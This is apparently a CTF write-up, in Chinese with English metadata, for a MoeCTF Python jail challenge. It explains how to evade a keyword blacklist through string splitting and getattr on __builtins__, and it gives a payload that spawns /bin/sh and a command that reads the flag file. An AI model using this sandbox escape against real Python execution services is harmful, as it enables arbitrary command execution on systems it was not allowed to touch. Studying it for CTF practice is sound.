# ez ban ja1l - WriteUp

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-9FFDC394E684BF14`
> Repository: jcshan709/MoeCTF2026-WriteUp
> Original path: sandbox/ez_ban_ja1l.md
> Source: https://github.com/jcshan709/MoeCTF2026-WriteUp/blob/81536b80a9a2cb44430ea635959441b3c392bc40/sandbox/ez_ban_ja1l.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

通过阅读代码易知，程序通过简单的字符串黑名单匹配来禁止os exec eval import system指令 通过字符串拆分的方式就可以绕过，如将import拆成imp+ort 但是这种方式只能用于字符串，那应该怎样 import 呢？ 内置函数getattr可以做到这一点 getattr食用说明 因此，我们只要调用builtins中的import即可

## Concept

通过阅读代码易知，程序通过简单的字符串黑名单匹配来禁止os exec eval import system指令 通过字符串拆分的方式就可以绕过，如将import拆成imp+ort 但是这种方式只能用于字符串，那应该怎样 import 呢？ 内置函数getattr可以做到这一点 getattr食用说明 因此，我们只要调用builtins中的import即可

## Objective

Reproduce the documented solution for ez ban ja1l - WriteUp and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 构造Payload
- 构造Payload (command 2)

## Tools

python

## Phases

### analysis: 构造Payload

注：如果你使用env来获取环境变量，会得到假的flag，格式与moectf不一致

```python
getattr(getattr(__builtins__, '__impor' + 't__')('o' + 's'), 'syst' + 'em')('/bin/sh')
```

### analysis: 构造Payload (command 2)

注：如果你使用env来获取环境变量，会得到假的flag，格式与moectf不一致

```bash
cat /tmp/flag
<REDACTED_FLAG>
```

## Source

- Repository: `jcshan709/MoeCTF2026-WriteUp`
- Path: `sandbox/ez_ban_ja1l.md`
- Commit: `81536b80a9a2cb44430ea635959441b3c392bc40`
- URL: https://github.com/jcshan709/MoeCTF2026-WriteUp/blob/81536b80a9a2cb44430ea635959441b3c392bc40/sandbox/ez_ban_ja1l.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
